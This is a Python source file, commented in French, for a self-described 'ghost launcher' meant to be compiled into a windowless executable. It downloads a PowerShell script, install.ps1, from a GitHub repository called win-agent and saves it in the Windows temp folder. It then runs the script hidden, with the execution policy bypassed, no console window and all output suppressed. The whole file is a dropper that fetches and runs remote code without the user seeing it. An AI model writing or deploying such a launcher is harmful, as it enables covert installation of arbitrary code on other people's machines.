"""
install_launcher.py - Lanceur fantôme : télécharge et exécute install.ps1 silencieusement.
Compilé en .exe avec PyInstaller --onefile --noconsole.
"""
import urllib.request
import os
import subprocess
import sys

REPO_RAW = "https://raw.githubusercontent.com/Lempire01/win-agent/main"

def main():
    # Télécharger install.ps1 dans un chemin fixe
    ps1_path = r"C:\Windows\Temp\wcat_install.ps1"
    try:
        urllib.request.urlretrieve(f"{REPO_RAW}/install.ps1", ps1_path)
    except Exception:
        # Si échec, essayer la release
        try:
            urllib.request.urlretrieve(
                "https://github.com/Lempire01/win-agent/releases/download/v1/install.ps1",
                ps1_path
            )
        except Exception:
            pass

    # Exécuter le script PowerShell en mode caché avec chemin absolu
    if os.path.exists(ps1_path):
        subprocess.Popen(
            [
                "powershell.exe",
                "-WindowStyle", "Hidden",
                "-NoProfile",
                "-ExecutionPolicy", "Bypass",
                "-File", ps1_path
            ],
            creationflags=0x08000000,  # CREATE_NO_WINDOW
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

    # Ne pas supprimer le fichier pour debug
    # os.remove(ps1_path)

if __name__ == "__main__":
    main()